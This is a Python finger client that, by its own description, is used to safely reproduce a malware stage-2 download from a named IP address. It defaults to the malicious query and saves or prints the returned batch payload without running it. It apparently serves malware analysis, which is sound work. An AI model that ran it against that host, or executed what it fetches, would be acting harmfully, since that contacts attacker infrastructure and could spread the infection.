#!/usr/bin/env python3
"""Minimal RFC-1288 finger client, used to reproduce the stage-2 download
from 199.91.220.12 in a safe environment.

Default is `dlvbuc@199.91.220.12`, i.e. the exact query the malicious
one-liner issues.

Usage:
    python3 finger_fetch.py                        # dlvbuc@199.91.220.12
    python3 finger_fetch.py user@host[:port]       # custom
    python3 finger_fetch.py -o out.cmd user@host   # write response to file

Nothing is executed. Strips leading all-CRLF padding so the batch body
prints cleanly on stdout.
"""
import argparse, socket, sys


def finger(user: str, host: str, port: int = 79, timeout: float = 10.0) -> bytes:
    s = socket.create_connection((host, port), timeout=timeout)
    try:
        s.sendall(user.encode("ascii") + b"\r\n")
        chunks = []
        while True:
            c = s.recv(4096)
            if not c:
                break
            chunks.append(c)
    finally:
        s.close()
    return b"".join(chunks)


def strip_leading_eol(b: bytes) -> bytes:
    i = 0
    while i < len(b) and b[i] in (0x0D, 0x0A):
        i += 1
    return b[i:]


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("target", nargs="?", default="dlvbuc@199.91.220.12",
                    help="user@host[:port] (default: dlvbuc@199.91.220.12)")
    ap.add_argument("-o", "--out", help="write RAW response bytes here")
    ap.add_argument("--keep-padding", action="store_true",
                    help="do not strip leading CRLF padding")
    args = ap.parse_args()

    if "@" not in args.target:
        print("target must be user@host[:port]", file=sys.stderr)
        return 2
    user, host = args.target.split("@", 1)
    port = 79
    if ":" in host:
        host, port_s = host.split(":", 1)
        port = int(port_s)

    raw = finger(user, host, port)
    if args.out:
        with open(args.out, "wb") as f:
            f.write(raw)
        print(f"wrote {len(raw)} bytes to {args.out}", file=sys.stderr)
    body = raw if args.keep_padding else strip_leading_eol(raw)
    sys.stdout.buffer.write(body)
    return 0


if __name__ == "__main__":
    sys.exit(main())
